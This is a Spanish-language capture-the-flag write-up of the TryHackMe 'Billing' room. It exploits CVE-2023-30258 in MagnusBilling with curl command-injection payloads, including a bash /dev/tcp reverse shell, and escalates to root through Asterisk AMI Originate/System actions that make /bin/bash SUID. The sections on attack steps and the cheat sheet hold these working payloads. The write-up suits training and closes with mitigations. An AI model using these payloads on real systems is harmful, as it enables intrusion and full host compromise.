# Billing — TryHackMe Writeup

![Portada](./Imagenes/1%20Banner%20sala%20completada.png)

## Metadata

| Campo | Valor |
| --- | --- |
| Plataforma | TryHackMe |
| Sala | Billing |
| Dificultad | Easy |
| Vector inicial | CVE-2023-30258 (MagnusBilling 7.x — command injection) |
| Vector de escalada | Asterisk AMI como root + `Originate`/`System` → SUID bash |
| Flags | `user.txt` ✓ / `root.txt` ✓ |
| Herramientas | nmap, curl, nc, payloads bash `/dev/tcp`, AMI CLI |

---

## 1. Resumen ejecutivo

Billing es una máquina con un stack de telefonía IP (Asterisk PBX) y facturación VoIP (MagnusBilling 7.x) corriendo sobre Apache/Debian. El acceso inicial se consigue explotando una **command injection** en el endpoint `icepay.php` de MagnusBilling (CVE-2023-30258), obteniendo una reverse shell como el usuario `asterisk` (uid 1001). La escalada a root llega por el **Asterisk Manager Interface (AMI)**: el usuario `magnus` tiene privilegios `command` y `originate`, el daemon corre como **root**, y un `Action: Originate` con `Application: System` ejecuta comandos shell arbitrarios dentro del proceso root. El killshot es un `chmod 4755 /bin/bash` seguido de `bash -p`.

---

## 2. Recon & Enumeración

### 2.1 Escaneo de puertos

Primer paso estándar: descubrir la superficie de ataque con nmap.

```bash
# Escaneo rápido de puertos comunes + versiones + scripts por defecto
nmap -sC -sV billing.thm
```

![Resultado de nmap](./Imagenes/2%20Escaneo%20con%20Nmap.png)

- _Se ejecutó un 2do escaneo contra todos los puertos a fin de determinar existencia de servicios no convencionales_

```bash
# Barrido de puertos completo
nmap -p- billing.thm
```

![Resultado de nmap completo](./Imagenes/2B%20Escaneo%20con%20Nmap%20completo.png)

Resultado del barrido completo:

| Puerto | Servicio | Observación |
| --- | --- | --- |
| 22 | SSH | OpenSSH, sin credenciales — descartado de entrada |
| 80 | HTTP | Apache/2.4.62 (Debian) |
| 3306 | MySQL | Intentos root/billing fallidos pre-RCE |
| 5038 | Asterisk AMI | Asterisk Call Manager/2.10.6 |

El puerto **5038** es la señal más importante: no es un puerto web típico, es el **Asterisk Manager Interface**, y en una máquina "Billing" (PBX + facturación) es la puerta natural.

### 2.2 Identificación del servicio web

Accediendo a `http://billing.thm/`, el vhost resuelve a `billing.thm` (configurado en `/etc/hosts` o DNS) y sirve **MagnusBilling 7.x** en `/mbilling/`.

```bash
# Confirmar el framework y su versión
curl -s http://billing.thm/mbilling/ | grep -i -E "version|magnus"
```

![App web](./Imagenes/3%20Login%20de%20Magnus%20Billing.png)

MagnusBilling 7.x tiene un CVE conocido de command injection: **CVE-2023-30258**. Ese es el vector de entrada.

---

## 3. FASE 1 — Acceso inicial (RCE como `asterisk`)

### 3.1 Análisis del sink vulnerable

El sink está en `/mbilling/lib/icepay/icepay.php`.

![Directorio lib/icepay](./Imagenes/4%20Directorio%20lib.png)

El código hace literalmente esto:

```php
// icepay.php — versión vulnerable (resumen del sink)
$democ = $_GET['democ'];
if (strlen($democ) > 5) {
    exec("touch " . $_GET['democ'] . '.txt');  // concatenación directa sin escapar
}
```

- `exec()` pasa la cadena a `/bin/sh -c`, por lo que cualquier carácter de shell (`;`, `|`, `$(...)`, backticks) se convierte en ejecución arbitraria.
- El código **agrega `.txt`** al final — detalle clave: el archivo generado se llama `pwn.txt.txt` si inyectás `pwn`.
- La respuesta HTTP no devuelve stdout (exec **blind**): el output hay que leerlo de otro lado.

### 3.2 Confirmación de la command injection

Payload blind: inyectamos un comando que escriba su output en un archivo que después podemos leer vía el listado del directorio vulnerable.

```bash
# Inyección: creamos un archivo cuya salida de `id` queda en el webroot
curl -s "http://billing.thm/mbilling/lib/icepay/icepay.php" \
  --get \
  --data-urlencode "democ=testfile;id > /var/www/html/mbilling/lib/icepay/out;#"
```

Desglose del payload:

- `--data-urlencode` — codifica el parámetro completo (los `;` y espacios serían caracteres problemáticos en la URL).
- `testfile;` — satisface el `strlen > 5` del `touch` original.
- `id > ...` — el comando inyectado: nos escribe `uid=1001(asterisk)`.
- `#` — comenta el `.txt` que el código agrega, evitando que el redirect quede roto.

![Confirmación RCE](./Imagenes/5%20Confirmacion%20de%20RCE.png)

**Confirmado: ejecución como `asterisk` (uid 1001).**

### 3.3 Reverse shell estable

Para pasar de RCE blind a interacción, lanzamos una reverse shell. El listener en Kali:

```bash
# Listener en la máquina atacante
nc -lvnp 4444
```

Payload vía icepay.php:

```bash
# Reverse shell bash clásica vía /dev/tcp
curl -s "http://billing.thm/mbilling/lib/icepay/icepay.php" \
  --get \
  --data-urlencode "democ=testfile;bash -c 'sh -i >& /dev/tcp/IP/PUERTO 0>&1';#"
```

Desglose:

- `>& /dev/tcp/IP/PUERTO 0>&1` — redirige stdin/stdout/stderr del shell interactivo al socket TCP hacia nuestra IP.
- El `sh -i` es el shell interactivo; toda su E/S viaja por la reverse.

La shell cruda es inestable (no maneja Ctrl+C, ni `su`, ni tab-completion). La estabilizamos con un pseudo-TTY de Python:

```bash
# Dentro de la reverse shell: spawn de bash con pty completo
python3 -c 'import pty; pty.spawn("/bin/bash")'
# En Kali, en otra ventana:
# stty raw -echo   # (opcional, para Ctrl+Z funcional)
```

![Reverse shell](./Imagenes/6%20Reverse%20shell%20conectada.png)

---

## 4. FASE 2 — Post-exploration (como `asterisk`)

### 4.1 user.txt

El usuario `magnus` tiene home en `/home/magnus/`. Ahí está la flag:

```bash
# Leer la user flag
cat /home/magnus/user.txt
```

![user.txt](./Imagenes/7%20Contenido%20de%20bandera%20user.png)

### 4.2 Enumeración interna

Chequeo estándar de vectores de escalada:

```bash
# ¿Qué puede hacer asterisk con sudo?
sudo -l

# Binarios SUID no estándar
find / -perm -4000 -type f 2>/dev/null

# Kernel (¿exploits locales?)
uname -a

# Credenciales en configs legibles
cat /etc/asterisk/manager.conf
find /var/www -name "*.php" -exec grep -il "password\|dbpass" {} \; 2>/dev/null
```

Hallazgos clave:

1. **`sudo -l`**: `(ALL) NOPASSWD: /usr/bin/fail2ban-client` — asterisk puede correr fail2ban-client como root.
2. **SUIDs**: todos estándar, sin vector.
3. **Kernel 6.1.140**: fresh, sin exploits locales obvios.
4. **`ps aux`** (el hallazgo más importante):

```bash
# Ver qué procesos corren y como qué usuario
ps aux | grep asterisk
```

![ps aux](./Imagenes/8%20Procesos%20relacionados%20a%20Asterisk.png)

```bash
root  1378  ... /usr/sbin/asterisk        ← DAEMON COMO ROOT
asterisk  1261-1266  ... /usr/sbin/apache2 -k start  ← Apache workers como asterisk
```

**El daemon Asterisk corre como root.** Todo lo que ejecute vía su interfaz de control se ejecuta como root.

1. **`manager.conf`** — credenciales del AMI:

```bash
[magnus]
secret = magnussolution
deny=0.0.0.0/0.0.0.0
permit=127.0.0.1/255.255.255.0
write = system,call,agent,user,config,command,reporting,originate
```

- Usuario/secret: `magnus` / `magnussolution`.
- `permit=127.0.0.1` → **el login AMI solo funciona desde localhost** (hay que hacerlo desde la reverse shell, no desde la máquina atacante).
- `write = ...,command,originate` → podemos ejecutar comandos CLI del daemon (`Action: Command`) y lanzar llamadas con aplicaciones (`Action: Originate`).

### 4.3 Vector descartado: fail2ban

La ruta "sobrescribir configs/scripts de fail2ban" se explora a fondo:

```bash
# Jails activos y sus acciones
cat /etc/fail2ban/jail.local
ls -la /etc/fail2ban/action.d/

# ¿Algo escribible por asterisk en el árbol fail2ban?
find /etc/fail2ban -writable
```

![fail2ban](./Imagenes/9A%20Jails%20de%20F2B%20Client.png)

![fail2ban](./Imagenes/9B%20Jails%20de%20F2B%20Client.png)

![fail2ban](./Imagenes/9C%20Jails%20de%20F2B%20Client.png)

![fail2ban](./Imagenes/9D%20Jails%20de%20F2B%20Client.png)

![fail2ban](./Imagenes/9E%20Jails%20de%20F2B%20Client.png)

Resultado: 8 jails (`ast-cli-attck`, `asterisk-manager`, `ast-hgc-200`, `mbilling_ddos`, `mbilling_login`, `sshd`, etc.) con acción `iptables-allports` y `logpath=/var/log/asterisk/messages`. **Pero todo el árbol `/etc/fail2ban` es root-owned y nada es escribible por `asterisk`**, y el log de Asterisk tampoco (`/var/log/asterisk` es `root:root 755`). Vector muerto.

### 4.4 Decisión táctica

Descartados fail2ban, SUIDs, kernel y cron. Queda una puerta clara: **el AMI con privilegios `command` + `originate`, contra un daemon que corre como root**. Esa es la vía de escalada.

---

## 5. FASE 3 — Escalada a root vía AMI

### 5.1 Login AMI desde localhost

Conectamos al AMI desde dentro de la reverse shell (el `permit=127.0.0.1` lo exige):

```bash
# Conexión al AMI local dentro de la víctima
nc 127.0.0.1 5038
```

Login:

```bash
Action: Login
Username: magnus
Secret: magnussolution

```

![Login AMI](./Imagenes/10%20Conexion%20con%20AMI%20en%20localhost.png)

```bash
Response: Success
Message: Authentication accepted
Privilege: system,all
```

Confirmamos que `Action: Command` funciona ejecutando el CLI del daemon:

```bash
Action: Command
Command: core show version

```

![Version de AMI](./Imagenes/11%20Version%20de%20Asterisk.png)

```bash
Response: Follows
Asterisk 13.35.0 built by root @ Billing on a x86_64 running Linux on 2024-03-27 19:51:55 UTC
```

`built by root` + `ps aux` confirman: **el CLI se ejecuta como root**.

> **Nota sobre comportamiento del objetivo ante logins desde el exterior:** desde Kali el login devolvía `Authentication failed` (el `permit` rechaza IPs externas). Desde `127.0.0.1` entra sin problema. Además, cada bloque AMI debe cerrarse con una **línea en blanco** (`\r\n\r\n`), si no el servidor no lo procesa.

### 5.2 Intento fallido #1: `module load`

Primer intento: cargar un `.so` con constructor que ejecute `chmod 4755 /bin/bash` al cargarse.

```c
// root.c — módulo mínimo con constructor
#include <stdlib.h>

__attribute__((constructor))
void init(void) {
    system("chmod 4755 /bin/bash");
}
```

Compilado en Kali y transferido a la víctima en base64:

```bash
# En Kali
gcc -shared -fPIC -o root.so root.c
base64 -w0 root.so        # codificar sin saltos de línea

# En la víctima
echo '<BASE64>' | base64 -d > /tmp/root.so
```

Carga vía AMI:

```bash
Action: Command
Command: module load /tmp/root.so

```

![Module load blacklist](./Imagenes/12%20Carga%20de%20modulo%20no%20permitida.png)

```bash
Response: Error
Message: Command blacklisted
```

**Diagnóstico:** Asterisk 13 tiene una blacklist **hardcodeada** de comandos CLI para el AMI — `module load` está dentro. No hay whitelist/blacklist editable en `manager.conf` (verificado: no hay directivas `blacklist=`/`permit` de comandos en el archivo). Esta vía queda muerta.

### 5.3 Intento fallido #2: `Originate` con `Local/1001@default`

Segundo intento: usar `Action: Originate` (habilitado por `write = ...,originate,...`) con la aplicación `Exec`:

```bash
Action: Originate
Channel: Local/1001@default
Application: Exec
Data: chmod 4755 /bin/bash
Exten: s
Context: default
Priority: 1

```

![Originate failure](./Imagenes/13%20Intento%20de%20usar%20Action%20Originate.png)

```bash
Event: OriginateResponse
Response: Failure
Reason: 0
```

**Diagnóstico (de los eventos del AMI):** el canal Local **sí se creó**, pero el leg 2 entró a la extensión `1001` del contexto `default`, que ejecuta `AppDial2` (llamada saliente). Como no hay endpoint SIP registrado que conteste, `AppDial2` cuelga (`Hangup, Cause: 0`) **antes de que el canal se responda**, y el `Application: Exec` del Originate nunca se dispara.

> **Regla clave aprendida:** el `Application` de un `Originate` se ejecuta cuando el canal **se responde** (`Answer`). Con canales Local, eso depende del dialplan del leg 2. Hay que elegir una extensión que responda.

### 5.4 Análisis del dialplan

Inspeccionamos los contextos vía AMI:

```bash
Action: Command
Command: dialplan show default

```

![Analisis del dialplan](./Imagenes/14%20Analisis%20del%20dialplan.png)

```bash
[ Context 'default' created by 'pbx_lua' ]
  '1234' =>  hint: SIP/1234
  Include => 'demo'
  Alt. Switch => 'Lua/'
```

El contexto `default` está casi vacío; hereda `demo`. El listado completo:

```bash
Action: Command
Command: dialplan show demo

```

![Dialplan demo](./Imagenes/15%20Dialplan%20demo.png)

La extensión candidata:

```bash
's' =>  1. Wait(1)
        2. Answer()      ← EL CANAL SE RESPONDE ACÁ
        ...
```

`s@demo` ejecuta `Answer()` en su priority 2 → el canal Local se establece → el `System` del Originate corre.

### 5.5 Killshot: `Originate` + `System` → SUID bash

```bash
Action: Originate
Channel: Local/s@demo
Application: System
Data: chmod 4755 /bin/bash
Exten: s
Context: demo
Priority: 1

```

Desglose:

- `Channel: Local/s@demo` — el leg 2 del canal Local entra a la extensión `s` del contexto `demo`.
- `Exten: s` / `Context: demo` — destino del leg 2.
- `Application: System` — corre `Data` como shell dentro del proceso del canal (**root**).
- Sin `Async: yes` — así vemos el `OriginateResponse` real en la misma sesión.
- Línea en blanco final — cierra el bloque AMI.

![Originate success](./Imagenes/16%20Originate%20exitoso%20con%20System.png)

Eventos clave que confirman la ejecución:

```bash
Event: Newstate
ChannelStateDesc: Up         ← leg 2 respondió (Answer())

Event: DialEnd
DialStatus: ANSWER           ← llamada establecida → System corre
```

> **Nota:** el `System` no genera un evento visible en el AMI (no es una app de dialplan con eventos). La verificación real es en el filesystem, no en el AMI.

---

## 6. FASE 4 — Root & flag

### 6.1 Verificación del SUID

```bash
# Verificar que /bin/bash quedó SUID root
ls -la /bin/bash
```

```bash
-rwsr-xr-x 1 root root 1265648 Apr 18  2025 /bin/bash
```

La `s` en la posición de owner (`-rws`) confirma: **SUID root aplicado**.

### 6.2 Escalada y root.txt

```bash
# Escalar: bash -p preserva el uid efectivo (sin -p, bash descarta el SUID)
bash -p

# Verificar identidad
id
whoami
```

![Root](./Imagenes/17%20Shell%20como%20root%20iniciada.png)

```bash
uid=1001(asterisk) gid=1001(asterisk) euid=0(root) groups=1001(asterisk)
```

Flag final:

```bash
cat /root/root.txt
```

![root.txt](./Imagenes/18%20Flag%20root%20obtenida.png)

---

## 7. Análisis post-explotación

### 7.1 Causa raíz

Tres eslabones, tres causas raíz distintas:

1. **Entrada (CVE-2023-30258):** `icepay.php` concatena input del usuario directo en `exec("touch " . $_GET['democ'] . '.txt')`. El dev trató el parámetro como dato; el shell lo trató como código. Command injection de manual.
2. **Credenciales:** secret AMI `magnussolution` (nombre de producto, guessable) en un `manager.conf` legible por el usuario `asterisk`. Reuso de secrets débiles + permisos flojos.
3. **Escalada:** daemon Asterisk corriendo como **root** sin separación de privilegios, más un usuario AMI de aplicación con `write = command,originate`. Un PBX con privilegios de command expuesto = RCE-root de fábrica.

### 7.2 Alternativas que existieron

- **`module load` con `.so` constructor:** válido en Asterisk sin blacklist de module commands; aquí muerto por la blacklist hardcodeada de Asterisk 13.
- **`config reload` + `modules.conf`:** si `/etc/asterisk/modules.conf` fuera escribible, dlopen como root sin pasar por el blacklist.
- **MySQL con privilegio FILE:** extraer credenciales de MagnusBilling (`config.php`) y usar `SELECT ... INTO OUTFILE` para escribir `/etc/cron.d/` o `/root/.ssh/authorized_keys`.
- **Scripts Lua de MagnusBilling (`pbx_lua`):** el dialplan usa `pbx_lua`; si algún `.lua` es escribible por `asterisk`, `os.execute()` = root directo.
- **fail2ban:** las jails custom (`logpath=/var/log/asterisk/messages`, acción `iptables-allports`) permitían bans como root; muertas porque todo el árbol es root-owned y el log tampoco es escribible.
- **La elegida: `Originate` + `Local/s@demo` + `System`.** Cero binarios, cero compilación, cero archivos — solo el protocolo AMI.

### 7.3 Mitigación

**Aplicación (MagnusBilling):**

- Parchar a la versión que corrige CVE-2023-30258.
- Fix defensivo: `escapeshellarg($_GET['democ'])` o reemplazar `exec("touch ...")` por `file_put_contents()` puro — sin shells para operaciones de archivo.

**Asterisk:**

- Correr el daemon como usuario `asterisk` (no root). En systemd: `User=asterisk` en el unit. Los puertos 5060/5038 no son <1024, no requieren root.
- Secret AMI random de 32+ bytes, no `magnussolution`.
- Quitar `command,originate` del usuario AMI de la app; crear usuarios con privilegios mínimos (`read = system,call,log`).
- `permit` a la subnet real de la app, no `/24` entero.

**Host:**

- `manager.conf` con `640 root:asterisk` como mínimo; mejor `600`.
- Monitorear cambios de SUID en binarios de sistema (`chmod 4755 /bin/bash` es exactamente el movimiento disparado; un EDR lo alerta).
- Revisar `sudo -l` periódicamente: `NOPASSWD: /usr/bin/fail2ban-client` es un vector latente si fail2ban se vuelve escribible.

---

## 8. Cheat sheet de comandos

| Fase | Comando | Propósito |
| --- | --- | --- |
| Recon | `nmap -sC -sV billing.thm`, `nmap -p- billing.thm` | Superficie de ataque: 22, 80, 3306, 5038 |
| RCE | `curl -s ".../icepay.php" --get --data-urlencode "democ=testfile;id > out;#"` | Command injection blind |
| RCE | `curl -s ".../icepay.php" --get --data-urlencode "democ=testfile;bash -c 'sh -i >& /dev/tcp/IP/PUERTO 0>&1';#"` | Reverse shell |
| Estabilizar | `python3 -c 'import pty; pty.spawn("/bin/bash")'` | PTY completo en la reverse shell |
| Enumeración | `ps aux \| grep asterisk` | Hall clave: daemon como root |
| Enumeración | `cat /etc/asterisk/manager.conf` | Credenciales AMI + privilegios |
| Enumeración | `sudo -l` / `find / -perm -4000` / `uname -a` | Vectores de escalada estándar |
| AMI | `nc 127.0.0.1 5038` + `Action: Login` | Acceso AMI (solo desde localhost) |
| AMI | `Action: Command` + `dialplan show demo` | Inspección del dialplan |
| Killshot | `Action: Originate` + `Channel: Local/s@demo` + `Application: System` + `Data: chmod 4755 /bin/bash` | Ejecución como root |
| Root | `bash -p` + `id` | SUID bash → euid=0 |

---

## 9. Lecciones aprendidas

1. **Protocolo AMI:** cada bloque debe cerrarse con línea en blanco; sin ella el servidor no lo procesa (bloque colgado = tiempo perdido).
2. **`Originate` exige respuesta del canal:** el `Application` se dispara cuando el canal recibe un `Answer`. Con canales Local, la extensión del leg 2 decide si la llamada se completa. `Local/1001@default` falló por `AppDial2` (dial-out que cuelga sin endpoint SIP); `Local/s@demo` funcionó por `Answer()`.
3. **Blacklists hardcodeadas:** Asterisk 13 blacklist `module load` vía AMI; no hay config editable para eso. Siempre hay rutas alternativas (`Originate`/`System` es la más limpia).
4. **`ps aux` antes de asumir:** el hall "el daemon corre como root" reorientó toda la táctica. Un process listing rápido habría ahorrado la exploración de fail2ban.
5. **SUID bash:** `bash -p` es obligatorio — sin `-p` bash descarta el SUID y vuelve al uid real.
6. **Blind RCE → output lateral:** cuando el sink no devuelve stdout, escribir el resultado a un archivo legible por otra vía (listado de directorio, vhost, etc.).
7. **`permit` del AMI:** `127.0.0.1` no es una barrera real si ya tenés shell en la víctima; solo obliga a conectar desde adentro.
